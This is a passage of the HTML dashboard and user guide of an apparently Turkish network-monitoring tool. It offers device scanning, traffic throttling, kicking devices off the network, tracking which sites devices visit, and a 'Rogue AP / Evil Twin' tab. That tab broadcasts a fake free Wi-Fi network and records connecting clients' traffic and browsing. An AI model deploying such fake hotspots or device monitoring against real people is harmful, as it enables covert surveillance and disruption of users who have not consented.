      <p><strong>Genel Bakış</strong> ağ durumunu ve ana metrikleri gösterir. <strong>Cihazlar &amp; Kontrol</strong> IP, MAC, üretici ve cihaz durumlarını listeler. <strong>Cihaz Odak</strong> tek cihazın inceleme sonuçlarını gösterir. Port ve servis değerlendirmelerini yalnızca sahibi olduğunuz veya izinli hedeflerde çalıştırın. Tanı bilgileri her cihazda eksiksiz olmayabilir.</p>
      <h3 id="dx-guide-ids" style="color:var(--cyan)">3. IDS, paket kaydı ve bulgular</h3>
      <p><strong>Gelen Ping &amp; IDS</strong> algılanan olayları gösterir. Gerçek Suricata alarmı için harici sensörün EVE JSON kaydı gerekir. Kaynak yolunu uygulamayı başlatmadan önce PowerShell'de ayarlayın:</p>
      <pre style="white-space:pre-wrap;background:var(--panel-2);padding:12px;border-radius:9px">$env:DEDEKTIFX_SURICATA_EVE_PATH = "C:\\suricata\\log\\eve.json"</pre>
      <p>Önceden kaydedilmiş Ethernet PCAP dosyasını analiz etmek için:</p>
      <pre style="white-space:pre-wrap;background:var(--panel-2);padding:12px;border-radius:9px">$env:DEDEKTIFX_PCAP_PATH = "C:\\captures\\test.pcap"
python net_monitor.py</pre>
      <p>PCAP panelinde paket, protokol ve IP akış istatistikleri bulunur. PCAPNG, Wi-Fi Radiotap ve paket içerik analizi şu an desteklenmiyor. ZAP raporu için <code>DEDEKTIFX_ZAP_REPORT_PATH</code> değişkenini kullanabilirsiniz.</p>
      <h3 id="dx-guide-hotspot" style="color:var(--cyan)">4. Wi-Fi ve hotspot</h3>
      <p>Hotspot oluşturma Windows Wi-Fi Direct desteğine bağlıdır. <strong>Hotspot Trafik İzleme</strong> uygulamanın yönettiği sanal adaptördeki gelen/giden bayt ve paket sayaçlarını gösterir. Paket gövdesi, parola veya şifreli içerik toplamıyor. Kablosuz güvenlik bulguları adaptörün yakalama yeteneklerine bağlı olarak değişir.</p>
      <h3 id="dx-guide-defense" style="color:var(--cyan)">5. Savunma ve erişim kontrolü</h3>
      <p>Nmap gerekiyorsa ayrıca kurun. Yerel Windows güvenlik duvarıyla özel bir IPv4 adresini bu bilgisayardan engelleyip geri açabilirsiniz; bu işlem hedef cihazı router'dan atmaz:</p>
      <pre style="white-space:pre-wrap;background:var(--panel-2);padding:12px;border-radius:9px">python dedektifx_defense.py --target 192.168.1.25 --action block --approve
python dedektifx_defense.py --target 192.168.1.25 --action release --approve</pre>
      <p>Her savunma işleminin etkisini ve geri alındığını doğrulayın. İzinsiz ağlarda trafik bozacak işlemler uygulamayın.</p>
      <h3 style="color:var(--cyan)">6. Dünya haritası, raporlar ve akademik sunum</h3>
      <p><strong>Dünya Siber Tehdit Haritası</strong> harici sağlayıcı telemetrisidir; yerel alarm kaydı değildir. <strong>Olay Günlüğü</strong> ve <strong>Tüm Cihazlar &amp; Excel</strong> bölümlerinden desteklenen çıktıları inceleyin. Sunumda ölçüm zamanı, kapsam, bulgu, savunma ve tekrar test sonuçlarını ayrı belirtin.</p>
      <h3 id="dx-guide-help" style="color:var(--cyan)">7. Sorun giderme</h3>
      <details><summary><strong>Panel açılmıyor</strong></summary><p>Terminalde hata kontrolü yapın. Port doluysa <code>python net_monitor.py --port 8081</code> kullanın ve <code>http://127.0.0.1:8081</code> adresini açın.</p></details>
      <details><summary><strong>Hiç cihaz görünmüyor</strong></summary><p>Wi-Fi/Ethernet bağlantısını, Windows izinlerini, adaptör seçimini ve Npcap kurulumunu kontrol edin. İstemci izolasyonu keşfi kısıtlayabilir.</p></details>
      <details><summary><strong>Suricata / PCAP paneli boş</strong></summary><p>Dosya yolunu, dosya erişimini ve desteklenen biçimi kontrol edin. Suricata kurulmadan EVE alarmı oluşmaz. Klasik Ethernet PCAP haricindeki kayıtlar henüz desteklenmiyor.</p></details>
      <details><summary><strong>Hotspot çalışmıyor</strong></summary><p>Wi-Fi Direct desteği, adaptör sürücüsü ve Windows hotspot durumunu doğrulayın. Trafik sayacı bulunamıyorsa bu durum sonuç ekranında belirtilir.</p></details>
      <details><summary><strong>Bir müdahale başarısız</strong></summary><p>Yönetici yetkilerini, hedef kapsamını ve işletim sistemi yanıtını kontrol edin; arayüz mesajı tek başına doğrulama değildir.</p></details>
      <h3 style="color:var(--cyan)">8. Kapatma ve veri güvenliği</h3>
      <p>Uygulamayı terminalden kapatın; aktif işlemler varsa önce geri yüklemeyi doğrulayın. Olay kayıtları ve PCAP dosyaları hassas bilgiler içerebilir. Bu dosyaları açık kaynak GitHub deposuna yüklemeyin.</p>
      </article>
    </div>
  </section>

  <!-- TAB 2: CİHAZLAR & KONTROL -->
  <section class="section" id="tab-devices">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">Ağdaki Cihazlar, Özel Etiketler ve Erişim Kontrolü</h2>
          <div class="panel-hint"><b>👁️ İzle</b>: Trafik ve siteleri izle · <b>🐌 Yavaşlat</b>: Hızı sınırla · <b>⛔ Ağdan At</b>: Bağlantıyı kes · <b>🔍 Tara</b>: Açık portları tara</div>
        </div>
        <a class="btn btn-norm" href="/api/export_devices.csv"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg> Cihaz Listesini İndir (CSV)</a>
      </div>

      <div class="toolbar">
        <input class="search-input" id="devSearch" placeholder="IP, MAC, özel isim, üretici, cihaz türü veya son site ara...">
        <button class="filter-btn active" data-filter="all">Tümü</button>
        <button class="filter-btn" data-filter="active">Sadece Aktifler</button>
        <button class="filter-btn" data-filter="passive">Pasif / Ayrılanlar</button>
        <button class="filter-btn" data-filter="controlled">İzlenen / Kısıtlananlar</button>
        <span class="dev-count-hint" id="devCountHint"></span>
      </div>

      <div class="table-wrap">
        <table>
          <thead>
            <tr>
              <th>IP Adresi</th>
              <th>Cihaz Adı / Türü</th>
              <th>MAC / Üretici</th>
              <th>Son Ziyaret & Portlar</th>
              <th>Anlık Hız (↓/↑)</th>
              <th>Toplam Veri</th>
              <th>Ping</th>
              <th>Durum</th>
              <th>Müdahale & Odak</th>
            </tr>
          </thead>
          <tbody id="devTableBody"></tbody>
        </table>
      </div>
    </div>
  </section>

  <!-- TAB 3: CİHAZ ODAK & DERİN ANALİZ PANELİ -->
  <section class="section" id="tab-focus">
    <div class="toolbar">
      <select class="dev-select" id="focusSelect"></select>
      <button class="btn btn-ghost" onclick="switchTab('devices')">← Cihaz Listesine Dön</button>
    </div>

    <div id="focusEmpty" class="panel" style="text-align:center;padding:42px;color:var(--muted)">
      Henüz odaklanılacak bir cihaz seçilmedi. Yukarıdaki listeden bir cihaz seçin veya Cihazlar sekmesinden <b>"👁️ İzle"</b> butonuna basın.
    </div>

    <div id="focusContent" style="display:none">
      <div class="focus-banner">
        <div>
          <div class="brand-sub" id="fcSub">HEDEF CİHAZ ODAK MODU</div>
          <h2 style="margin:4px 0;font-size:22px" id="fcTitle">192.168.1.x</h2>
          <div style="font-size:12px;color:var(--muted)" id="fcMeta">MAC: - · Üretici: -</div>
        </div>
        <div class="btn-group" id="fcActions"></div>
      </div>

      <div class="kpi-grid">
        <div class="kpi">
          <div class="kpi-lbl"><span>Cihaz İndirme Hızı</span><span class="c-green">↓ RX</span></div>
          <div class="kpi-val c-green" id="fcDown">0.0 Kbps</div>
          <div class="kpi-sub" id="fcDownPeak">Zirve: 0.0 Kbps</div>
        </div>
        <div class="kpi">
          <div class="kpi-lbl"><span>Cihaz Yükleme Hızı</span><span class="c-cyan">↑ TX</span></div>
          <div class="kpi-val c-cyan" id="fcUp">0.0 Kbps</div>
          <div class="kpi-sub" id="fcUpPeak">Zirve: 0.0 Kbps</div>
        </div>
        <div class="kpi">
          <div class="kpi-lbl"><span>Cihaz Toplam Verisi</span><span>IO</span></div>
          <div class="kpi-val" id="fcTot">0 B</div>
          <div class="kpi-sub" id="fcTotSub">↓ 0 B · ↑ 0 B</div>
        </div>
        <div class="kpi">
          <div class="kpi-lbl"><span>Son Girilen Site</span><span class="c-indigo">SITE</span></div>
          <div class="kpi-val c-indigo" style="font-size:18px" id="fcApp">-</div>
          <div class="kpi-sub" id="fcPing">Ping: -</div>
        </div>
      </div>

      <div class="grid-focus">
        <div class="panel">
          <div class="panel-head">
            <div>
              <h2 class="panel-title">Cihazın Gerçek Zamanlı Trafik Grafiği (Kbps)</h2>
              <div class="panel-hint"><span class="c-green">● İndirme</span> &nbsp; <span class="c-cyan">● Yükleme</span> (Son 90 Saniye)</div>
            </div>
          </div>
          <canvas id="focusChart"></canvas>

          <div style="margin-top:18px;border-top:1px solid var(--border);padding-top:14px">
            <div class="panel-title" style="font-size:13px;margin-bottom:8px">🚫 Bu Cihaz İçin Site Engelleme (DNS Sinkhole)</div>
            <div class="toolbar" style="margin-bottom:8px">
              <input class="search-input" id="blockDomainInput" placeholder="Engellenecek site (örn: facebook.com, youtube.com)">
              <button class="btn btn-block" onclick="addBlockedDomain()">Siteyi Engelle</button>
              <button class="btn btn-ghost" style="padding:7px 10px;font-size:11.5px" onclick="quickBlockPreset('youtube.com')">+ YouTube</button>
              <button class="btn btn-ghost" style="padding:7px 10px;font-size:11.5px" onclick="quickBlockPreset('tiktok.com')">+ TikTok</button>
              <button class="btn btn-ghost" style="padding:7px 10px;font-size:11.5px" onclick="quickBlockPreset('instagram.com')">+ Instagram</button>
            </div>
            <div id="blockedDomainsList" style="display:flex;gap:6px;flex-wrap:wrap"></div>
          </div>
        </div>

        <div class="panel">
          <div class="panel-head">
            <div>
              <h2 class="panel-title">👣 Anlık Adım & Aktivite Zaman Tüneli</h2>
              <div class="panel-hint">Cihazın saniye saniye attığı ağ adımları</div>
            </div>
          </div>
          <div class="feed" id="fcTimeline" style="max-height:390px"></div>
        </div>
      </div>

      <!-- DERİN PORT & SERVİS TARAMA SONUÇLARI -->
      <div class="panel" style="margin-bottom:20px">
        <div class="panel-head">
          <div>
            <h2 class="panel-title"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg> Derin Port, Sürüm ve Banner Analizi (Active Probe)</h2>
            <div class="panel-hint">Hedef IP üzerindeki açık portları ve çalışan servislerin yanıt başlıklarını (Banner) analiz eder</div>
          </div>
          <button class="btn btn-watch" id="btnDeepScan" onclick="runDeepScan()"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg> Derin Port & Sürüm Tara</button>
        </div>
        <div id="deepScanResult" style="font-size:12.5px;color:var(--muted)">Tarama başlatmak için sağdaki butona tıklayın.</div>
        <div id="cveSearchBox" style="display:none;margin-top:14px;border-top:1px solid var(--border);padding-top:14px"></div>
      </div>

      <!-- ZAFİYET & YAMA TAKİP KAYITLARI -->
      <div class="panel" style="margin-bottom:20px">
        <div class="panel-head">
          <div>
            <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg> Cihaz Zafiyet & Yama Takibi</h2>
            <div class="panel-hint">Derin taramada bulduğunuz CVE kodlarını, risk seviyelerini ve yama durumlarını kalıcı olarak takip edin (logs/vulnerabilities.json)</div>
          </div>
          <div class="btn-group">
            <button class="btn btn-amber" onclick="promptAddVuln('', '', '')">+ Manuel CVE / Not Ekle</button>
            <a class="btn btn-ghost" href="/api/export_vulns.csv">CSV Raporu</a>
          </div>
        </div>
        <div class="feed" id="fcVulns" style="max-height:260px"></div>
      </div>

      <div class="grid-2">
        <div class="panel">
          <div class="panel-head">
            <h2 class="panel-title">Ziyaret Edilen Siteler (Sadeleştirilmiş)</h2>
            <input class="search-input" id="fcSiteFilter" style="max-width:220px;padding:6px 10px;font-size:12px" placeholder="Site ara...">
          </div>
          <div class="feed" id="fcSites" style="max-height:280px"></div>
        </div>
        <div class="panel">
          <div class="panel-head">
            <h2 class="panel-title">Bağlanılan Harici Sunucu IP'leri</h2>
            <span class="panel-hint">Uzak uç noktalar ve portlar</span>
          </div>
          <div class="feed" id="fcRemotes" style="max-height:280px"></div>
        </div>
      </div>
    </div>
  </section>

  <!-- TAB 4: SAHTE WI-FI (ROGUE AP / EVIL TWIN LAB) -->
  <section class="section" id="tab-rogue">
    <div class="ap-banner">
      <div style="display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:14px">
        <div>
          <div class="brand-sub" style="color:var(--amber)">SAHTE WI-FI (ROGUE AP) ÖZEL İZLEME VE KONTROL PANELİ</div>
          <h2 style="margin:4px 0;font-size:20px">Sahte Wi-Fi Bağlı Cihazlar, Trafik ve Erişim Yönetimi</h2>
          <div style="font-size:12px;color:var(--muted)">Yalnızca sahte Wi-Fi ağına (<span class="mono c-cyan">192.168.137.x</span>) bağlanan istemcileri, anlık hızlarını, toplam verilerini ve ziyaret ettikleri siteleri ayrı olarak izleyin.</div>
        </div>
        <div id="apStatusBadge" class="tag tag-off">YAYIN KAPALI</div>
      </div>
    </div>

    <div class="kpi-grid">
      <div class="kpi">
        <div class="kpi-lbl"><span>Bağlı Sahte Wi-Fi Cihazı</span><span class="c-amber">AP</span></div>
        <div class="kpi-val c-amber" id="rogueClientCount">0</div>
        <div class="kpi-sub" id="rogueActiveCountSub">0 aktif istemci</div>
      </div>
      <div class="kpi">
        <div class="kpi-lbl"><span>Sahte Wi-Fi İndirme</span><span class="c-green">↓ RX</span></div>
        <div class="kpi-val c-green" id="rogueDownKbps">0.0 Kbps</div>
        <div class="kpi-sub">Bağlı istemcilerin toplam ↓ hızı</div>
      </div>
      <div class="kpi">
        <div class="kpi-lbl"><span>Sahte Wi-Fi Yükleme</span><span class="c-cyan">↑ TX</span></div>
        <div class="kpi-val c-cyan" id="rogueUpKbps">0.0 Kbps</div>
        <div class="kpi-sub">Bağlı istemcilerin toplam ↑ hızı</div>
      </div>
      <div class="kpi">
        <div class="kpi-lbl"><span>Sahte Wi-Fi Veri Toplamı</span><span>IO</span></div>
        <div class="kpi-val" id="rogueTotalBytes">0 B</div>
        <div class="kpi-sub" id="rogueSubnetSub">Alt Ağ: 192.168.137.0/24</div>
      </div>
    </div>

    <div class="panel" style="margin-bottom:20px">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg> Sahte Wi-Fi Ağına Bağlanan Cihazlar ve Trafikleri</h2>
          <div class="panel-hint">Sahte Wi-Fi ağına kim bağlandı, IP/MAC/cihaz türü nedir, anlık ne kadar veri çekip gönderiyor ve hangi siteye giriyor</div>
        </div>
        <button class="btn btn-ghost" onclick="triggerScan()"><svg class="ico ico-sm" viewBox="0 0 24 24"><polyline points="23 4 23 10 17 10"/><path d="M20.49 15a9 9 0 1 1-2.12-9.36L23 10"/></svg> İstemcileri Tara</button>
      </div>
      <div class="table-wrap">
        <table style="min-width:960px">
          <thead>
            <tr>
              <th>İstemci IP</th>
              <th>Cihaz / Ad</th>
              <th>MAC / Üretici</th>
              <th>Anlık Trafik (↓/↑)</th>
              <th>Toplam Veri</th>
              <th>Son Site</th>
              <th>Durum & İşlem</th>
            </tr>
          </thead>
          <tbody id="rogueClientsBody"></tbody>
        </table>
      </div>
    </div>

    <div class="grid-2">
      <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title">🌐 Sahte Wi-Fi Cihazlarının Ziyaret Ettiği Siteler</h2>
          <span class="panel-hint">Sadece 192.168.137.x istemcileri</span>
        </div>
        <div class="feed" id="rogueSitesFeed" style="max-height:280px"></div>
      </div>
      <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title">📋 Sahte Wi-Fi Olayları</h2>
          <span class="panel-hint">Bağlanma ve trafik kayıtları</span>
        </div>
        <div class="feed" id="rogueEventsFeed" style="max-height:280px"></div>
      </div>
    </div>

    <div class="grid-2">
      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><path d="M5 12.55a11 11 0 0 1 14.08 0"/><path d="M1.42 9a16 16 0 0 1 21.16 0"/><path d="M8.53 16.11a6 6 0 0 1 6.95 0"/><circle cx="12" cy="20" r="1"/></svg> Sahte Wi-Fi Yayın Ayarları ve Kontrolü</h2>
            <div class="panel-hint">SSID ve şifre belirleyerek yayını başlatın veya durdurun</div>
          </div>
          <span class="tag tag-off" id="apConfigBadge">YAYIN KAPALI</span>
        </div>
        <div style="display:flex;flex-direction:column;gap:12px">
          <div>
            <div style="font-size:12px;color:var(--muted);margin-bottom:5px">Sahte Wi-Fi Adı (SSID)</div>
            <input class="search-input" style="width:100%" id="apSsidInput" value="Ucretsiz_WiFi_5G" placeholder="Örn: Kafe_Ucretsiz_WiFi">
          </div>
          <div>
            <div style="font-size:12px;color:var(--muted);margin-bottom:5px">Wi-Fi Şifresi (En az 8 karakter)</div>
            <input class="search-input" style="width:100%" id="apPassInput" value="12345678" placeholder="En az 8 karakter">
          </div>
          <div class="btn-group" style="margin-top:4px">
            <button class="btn btn-norm" id="btnStartAp" onclick="controlFakeWifi('start')"><svg class="ico ico-sm" viewBox="0 0 24 24"><polygon points="5 3 19 12 5 21 5 3"/></svg> Yayını Başlat</button>
            <button class="btn btn-block" id="btnStopAp" onclick="controlFakeWifi('stop')"><svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="5" y="5" width="14" height="14" rx="2"/></svg> Yayını Durdur</button>
            <button class="btn btn-amber" onclick="bulkRogueKick('block')"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><line x1="4.93" y1="4.93" x2="19.07" y2="19.07"/></svg> Sahte Wi-Fi Cihazlarını At</button>
            <button class="btn btn-ghost" onclick="bulkRogueKick('normal')"><svg class="ico ico-sm" viewBox="0 0 24 24"><polyline points="20 6 9 17 4 12"/></svg> Tümünü Geri Al</button>
          </div>
          <div id="apMsg" style="font-size:12px;color:var(--cyan)"></div>
        </div>
      </div>

      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title">📡 Yayın ve Sanal Ağ Geçidi Bilgisi</h2>
            <div class="panel-hint">Aktif sanal ağ arayüzü, IP yönlendirme ve istemci özeti</div>
          </div>
        </div>
        <div class="bar-list">
          <div class="bar-row">
            <div class="bar-top"><span>Sanal Ağ Geçidi (GW)</span><span class="mono c-cyan" id="apGwIpText">192.168.137.1</span></div>
            <div class="panel-hint" style="margin:0">Yayın açıldığında IP yönlendirme otomatik etkinleştirilir.</div>
          </div>
          <div class="bar-row">
            <div class="bar-top"><span>Sanal Arayüz</span><span class="mono c-green" id="apVifaceText">-</span></div>
            <div class="panel-hint" style="margin:0">Bağlanan cihazların hız, veri ve site trafiği bu tek sayfada toplanır.</div>
          </div>
        </div>
      </div>
    </div>
  </section>
<!-- TAB 5: ZİYARET EDİLEN SİTELER -->
  <section class="section" id="tab-dns">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/></svg> Ziyaret Edilen Web Siteleri (Cihaz Eşleştirmeli)</h2>
          <div class="panel-hint">Alt alan adları ve CDN sunucuları otomatik olarak ana siteye (örn. <b>facebook.com</b>, <b>youtube.com</b>) dönüştürülür.</div>
        </div>
        <div class="btn-group">
          <button class="btn btn-ghost" id="pauseDnsBtn" onclick="toggleDnsPause()"><svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="6" y="4" width="4" height="16"/><rect x="14" y="4" width="4" height="16"/></svg> Akışı Duraklat</button>
          <a class="btn btn-norm" href="/api/export_dns.csv"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg> CSV İndir</a>
        </div>
      </div>
      <div class="toolbar">
        <input class="search-input" id="dnsSearch" placeholder="Cihaz adı, IP adresi veya site adı ara (örn: facebook, youtube, iPhone)...">
        <label class="toggle-lbl">
          <input type="checkbox" id="showNoiseToggle" onchange="renderFeeds()">
          Arka plan telemetri/sistem isteklerini de göster
        </label>
      </div>
      <div class="feed" id="fullDnsFeed" style="max-height:580px"></div>
    </div>
  </section>

  <!-- TAB 6: CANLI AĞ TOPOLOJİSİ HARİTASI -->
  <section class="section" id="tab-topology">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="2.5"/><circle cx="5" cy="6" r="2"/><circle cx="19" cy="6" r="2"/><circle cx="5" cy="18" r="2"/><circle cx="19" cy="18" r="2"/><line x1="6.7" y1="7.2" x2="10.1" y2="10.3"/><line x1="17.3" y1="7.2" x2="13.9" y2="10.3"/><line x1="6.7" y1="16.8" x2="10.1" y2="13.7"/><line x1="17.3" y1="16.8" x2="13.9" y2="13.7"/></svg> Canlı Yerel Ağ Topolojisi ve Müdahale Haritası</h2>
          <div class="panel-hint">Canlı Sinir Ağı · Yakınlaştırdıkça detaylar açılır (Semantic Zoom) · Kategoriye tıkla: odaklan · Cihaza tıkla: yönet</div>
        </div>
        <div class="btn-group">
          <button class="filter-btn active" id="topoModeCluster" onclick="setTopoLayout('cluster')"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="2.5"/><circle cx="5" cy="6" r="2"/><circle cx="19" cy="6" r="2"/><circle cx="5" cy="18" r="2"/><circle cx="19" cy="18" r="2"/><line x1="6.7" y1="7.2" x2="10.1" y2="10.3"/><line x1="17.3" y1="7.2" x2="13.9" y2="10.3"/><line x1="6.7" y1="16.8" x2="10.1" y2="13.7"/><line x1="17.3" y1="16.8" x2="13.9" y2="13.7"/></svg> Canlı Sinir Ağı</button>
          <button class="filter-btn" id="topoModeTree" onclick="setTopoLayout('tree')"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="5" cy="12" r="2"/><circle cx="19" cy="6" r="2"/><circle cx="19" cy="18" r="2"/><path d="M7 12h5v-6h5M12 12v6h5"/></svg> Hiyerarşi</button>
          <button class="filter-btn" id="topoModeMatrix" onclick="setTopoLayout('matrix')"><svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/></svg> 500+ Matris</button>
        </div>
      </div>

      <div class="topo-controls">
        <input class="search-input" id="topoSearch" placeholder="Haritada IP, isim, MAC, marka veya tür ara...">
        <select class="dev-select" id="topoBrandFilter" style="min-width:165px;max-width:215px;padding:7.5px 11px;font-size:12px" onchange="onTopoFilterChange()">
          <option value="all">Tüm Markalar / Türler</option>
          <option value="apple">💻📱 Apple (MacBook / iPhone / Mac)</option>
          <option value="samsung">📱 Samsung</option>
          <option value="xiaomi">📱 Xiaomi / POCO / Redmi</option>
          <option value="android">📱 Diğer Android (Huawei/Oppo/Vivo)</option>
          <option value="windows">🖥️ Windows PC</option>
          <option value="network">🌐 Ağ / Modem / AP</option>
          <option value="iot">🏠 IoT / TV / Kamera / Yazıcı</option>
        </select>
        <label class="toggle-lbl">
          <input type="checkbox" id="topoGroupByBrand" onchange="onTopoFilterChange()">
          Marka/Cihaza Göre Ayır
        </label>
        <label class="toggle-lbl">
          <input type="checkbox" id="topoOnlyActive" checked onchange="onTopoFilterChange()">
          Sadece Aktifler
        </label>
        <label class="toggle-lbl" id="topoLabelToggleWrap">
          <input type="checkbox" id="topoShowLabels" onchange="drawTopology()">
          Etiketleri Artır
        </label>
        <button class="filter-btn" id="topoFreezeBtn" onclick="toggleTopoFreeze()" title="Mevcut görünümü ve yakalanan cihaz alanını dondurur"><svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="6" y="4" width="4" height="16"/><rect x="14" y="4" width="4" height="16"/></svg> Alanı Dondur</button>
        <button class="btn btn-watch" id="topoScanAreaBtn" onclick="scanTopoAreaDevices()" title="Bu alanda yakalanan cihazların tamamını derinlemesine tarar"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg> Alanı Tara</button>
        <button class="filter-btn" id="topoSimBtn" onclick="toggleTopoSim500()" title="Gerçek ağa dokunmadan 500 cihazlık ölçek testini önizler"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M9 3h6M10 3v6.5L4.5 19a2 2 0 0 0 1.7 3h11.6a2 2 0 0 0 1.7-3L14 9.5V3"/></svg> 500 Cihaz Önizleme</button>
        <span class="dev-count-hint" id="topoStatsHint"></span>
      </div>

      <div class="sim-banner" id="topoSimBanner">
        <span><b>🧪 Önizleme Modu Aktif:</b> Şu an 500 sanal cihazla ölçek testi görüntülüyorsunuz. Gerçek ağ verileriniz etkilenmez.</span>
        <button class="btn btn-amber" style="padding:4px 9px;font-size:11px" onclick="toggleTopoSim500()">Gerçek Ağa Dön</button>
      </div>

      <div class="topo-breadcrumb" id="topoBreadcrumb"></div>

      <div class="topo-shell">
        <div class="topo-stage" id="topoStage">
          <div class="topo-legend">
            <span><b class="c-cyan">●</b> Modem / Bu PC</span>
            <span><b class="c-green">●</b> Aktif</span>
            <span><b class="c-indigo">●</b> İzlemede</span>
            <span><b class="c-amber">●</b> Kısıtlı / Sahte Wi-Fi</span>
            <span><b class="c-red">●</b> Ağdan Atıldı</span>
            <span><b class="c-dim">●</b> Pasif</span>
          </div>
          <canvas id="topologyCanvas"></canvas>
          <div class="topo-matrix" id="topoMatrix"></div>
          <div class="topo-tooltip" id="topoTooltip"></div>
          <div class="topo-zoom-bar" id="topoZoomBar">
            <button title="Yakınlaştır" onclick="zoomTopo(1.22)">+</button>
            <button title="Uzaklaştır" onclick="zoomTopo(0.82)">−</button>
            <button title="Ekrana Sığdır" style="width:auto;padding:0 9px;font-size:11px" onclick="resetTopoView()">Sığdır</button>
          </div>
        </div>

        <aside class="topo-inspector" id="topoInspector">
          <div class="empty-state" style="padding:44px 12px">
            <div class="es-icon">🧭</div>
            Detaylarını görmek ve doğrudan müdahale etmek için haritadan bir cihaza tıklayın.
          </div>
        </aside>
      </div>
    </div>
  </section>

  <!-- TAB: GELEN PINGLER & IDS SAVUNMA -->
  <section class="section" id="tab-pings">
    <div class="panel" style="margin-bottom:20px">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">🎯 Hedef Merkezli Ping, Gecikme (RTT/Jitter) & TCP Yoklama</h2>
          <div class="panel-hint">Ağdaki bir cihazı seçip çoklu ping, TTL/jitter ve isteğe bağlı TCP port yanıtı ölçün</div>
        </div>
        <span class="tag tag-off" id="targetPingBadge">Hazır</span>
      </div>
      <div class="toolbar" style="margin-bottom:10px">
        <select class="dev-select" id="targetPingSelect" style="min-width:210px;max-width:280px" onchange="onTargetPingSelectChange()">
          <option value="">Cihaz Seç veya IP Yaz...</option>
        </select>
        <input class="search-input" id="targetPingIpInput" style="min-width:165px;max-width:210px" placeholder="Hedef IP (örn: 192.168.110.1)">
        <select class="dev-select" id="targetPingCountSelect" style="min-width:110px;max-width:130px">
          <option value="2">2 Paket</option>
          <option value="4" selected>4 Paket</option>
          <option value="8">8 Paket</option>
        </select>
        <input class="search-input" id="targetPingPortInput" style="min-width:120px;max-width:145px" placeholder="TCP Port (opsiyonel)">
        <button class="btn btn-watch" id="btnRunTargetPing" onclick="runTargetPing()">📡 Hedefe Ping At</button>
      </div>
      <div id="targetPingResult" style="font-size:12px;color:var(--muted)">Bir hedef seçin ve <b>Hedefe Ping At</b> butonuna basın.</div>
    </div>

    <div class="panel" style="margin-bottom:20px">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">🚨 Gelen Ping Takibi (IP'nize Ping Gönderen Cihazlar)</h2>
          <div class="panel-hint" id="incomingPingSummary">Kendi IP adresinize gelen ICMP ping isteklerini ve gönderen cihazları gerçek zamanlı takip eder</div>
        </div>
        <span class="tag tag-off" id="incomingPingBadge">0 Kaynak</span>
      </div>
      <div class="feed" id="incomingPingFeed" style="max-height:340px"></div>
    </div>

    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">🛡️ Pasif Savunma & IDS Alarmları (Evil Twin / ARP / DHCP / DNS)</h2>
          <div class="panel-hint" id="idsStatusSummary">NetGuardIDS motoru durumu kontrol ediliyor...</div>
        </div>
        <span class="tag tag-off" id="idsStatusBadge">IDS BEKLENİYOR</span>
      </div>
      <div class="feed" id="idsAlertsFeed" style="max-height:360px"></div>
    </div>
  <div class="panel" style="margin-top:20px">
    <div class="panel-head">
      <div>
        <h2 class="panel-title">🔐 Güvenlik, Yetki Durumu ve Denetim İzi</h2>
        <div class="panel-hint" id="privStatusHint">Yetki ve gizlilik durumu kontrol ediliyor...</div>
      </div>
      <div class="btn-group">
        <span class="tag tag-off" id="privStatusBadge">Yetki Kontrolü</span>
        <button class="btn btn-block" onclick="runEmergencyRestore()">🛡️ Acil Güvenli Sıfırlama</button>
      </div>
    </div>
    <div class="feed" id="securityAuditFeed" style="max-height:240px"></div>
  </div>
</section>

  <!-- TAB 7: OLAY GÜNLÜĞÜ -->
  <section class="section" id="tab-events">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">Sistem ve Güvenlik Olay Günlüğü</h2>
